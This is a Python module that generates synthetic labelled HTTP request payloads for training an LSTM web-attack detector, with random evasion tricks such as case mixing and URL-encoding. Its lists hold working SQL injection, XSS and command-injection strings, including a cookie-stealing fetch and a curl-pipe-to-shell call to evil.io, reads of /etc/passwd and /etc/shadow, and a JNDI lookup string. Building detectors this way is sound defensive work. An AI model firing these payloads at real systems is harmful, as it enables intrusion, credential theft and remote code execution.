"""Synthetic labelled request payloads for bootstrapping the LSTM.

Real training should use CSIC 2010 (see ``csic.py``). This generator exists so the
pipeline can be trained and tested end-to-end without downloading anything, and to add
obfuscated attack variants (inline comments, mixed case, URL-encoding) that plain regex
rules tend to miss.
"""

from __future__ import annotations

import random
from urllib.parse import quote

PATHS = ["/", "/products", "/product", "/search", "/cart", "/checkout", "/login", "/profile",
         "/orders", "/api/items", "/blog/post", "/contact", "/category", "/reviews"]
WORDS = ["laptop", "phone", "shoes", "red", "cotton", "kurta", "headphones", "book", "watch",
         "bag", "o'brien", "rahul", "priya", "delhi", "mumbai", "gift", "sale", "new arrivals"]
PARAMS = ["id", "q", "page", "sort", "category", "user", "ref", "lang", "size", "color", "item"]

SQLI = [
    "{v}' or '1'='1", "{v}' or 1=1--", "{v} or 1=1", "{v}' union select null,username,password from users--",
    "{v} union all select 1,2,3", "{v}'; drop table users--", "{v}' and sleep(5)--",
    "{v}' and 1=(select count(*) from information_schema.tables)--", "admin'--", "{v}' order by 3--",
    "{v}) or ('a'='a", "{v}' waitfor delay '0:0:5'--", "{v}' and benchmark(1000000,md5(1))#",
    "{v}' un/**/ion sel/**/ect 1,2--", "{v}'/**/or/**/1=1#", "{v}' || '1'='1",
]
XSS = [
    "<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "<svg/onload=alert('x')>",
    "javascript:alert(document.cookie)", "\"><script>fetch('//evil.io?c='+document.cookie)</script>",
    "<body onload=alert(1)>", "<iframe src=javascript:alert(1)>", "<a href=\"javascript:void(0)\" onmouseover=alert(1)>x</a>",
    "<scr<script>ipt>alert(1)</scr</script>ipt>", "<details open ontoggle=alert(1)>", "'-alert(1)-'",
    "<math><mtext></mtext><mglyph><svg><mtext><style><img src onerror=alert(1)>",
]
ABNORMAL = [
    "../../../../etc/passwd", "..\\..\\windows\\win.ini", "{v};cat /etc/passwd", "{v}|whoami",
    "{v}`id`", "$(curl evil.io/x.sh|sh)", "php://filter/convert.base64-encode/resource=index.php",
    "file:///etc/shadow", "{v}%00.jpg", "${{jndi:ldap://evil.io/a}}", "....//....//etc/passwd",
]


def _value(rng: random.Random) -> str:
    choice = rng.random()
    if choice < 0.4:
        return str(rng.randint(1, 99999))
    if choice < 0.8:
        return rng.choice(WORDS)
    return f"{rng.choice(WORDS)}@example.com"


def _mutate(payload: str, rng: random.Random) -> str:
    """Random evasion tricks: case mixing, whitespace swaps, URL-encoding."""
    if rng.random() < 0.3:
        payload = "".join(c.upper() if rng.random() < 0.5 else c for c in payload)
    if rng.random() < 0.2:
        payload = payload.replace(" ", rng.choice(["/**/", "+", "%20", "\t"]))
    if rng.random() < 0.15:
        payload = quote(payload, safe="")
    return payload


def _request(rng: random.Random, inject: str | None = None) -> str:
    path = rng.choice(PATHS)
    n = rng.randint(1, 3)
    params = rng.sample(PARAMS, n)
    target = rng.randrange(n) if inject is not None else -1
    pairs = [f"{p}={inject if i == target else _value(rng)}" for i, p in enumerate(params)]
    query = "&".join(pairs)
    if rng.random() < 0.3:  # sometimes send as a POST body instead of query string
        return f"{path} {query}"
    return f"{path}?{query}"


def generate(n: int = 20000, seed: int = 7) -> list[tuple[str, str]]:
    """Return ``n`` (payload, label) pairs, ~55% normal and the rest split across attacks."""
    rng = random.Random(seed)
    data: list[tuple[str, str]] = []
    for _ in range(n):
        r = rng.random()
        if r < 0.55:
            data.append((_request(rng), "normal"))
            continue
        label, templates = (("sqli", SQLI) if r < 0.72 else ("xss", XSS) if r < 0.88 else ("abnormal", ABNORMAL))
        attack = rng.choice(templates).format(v=_value(rng))
        data.append((_request(rng, _mutate(attack, rng)), label))
    return data
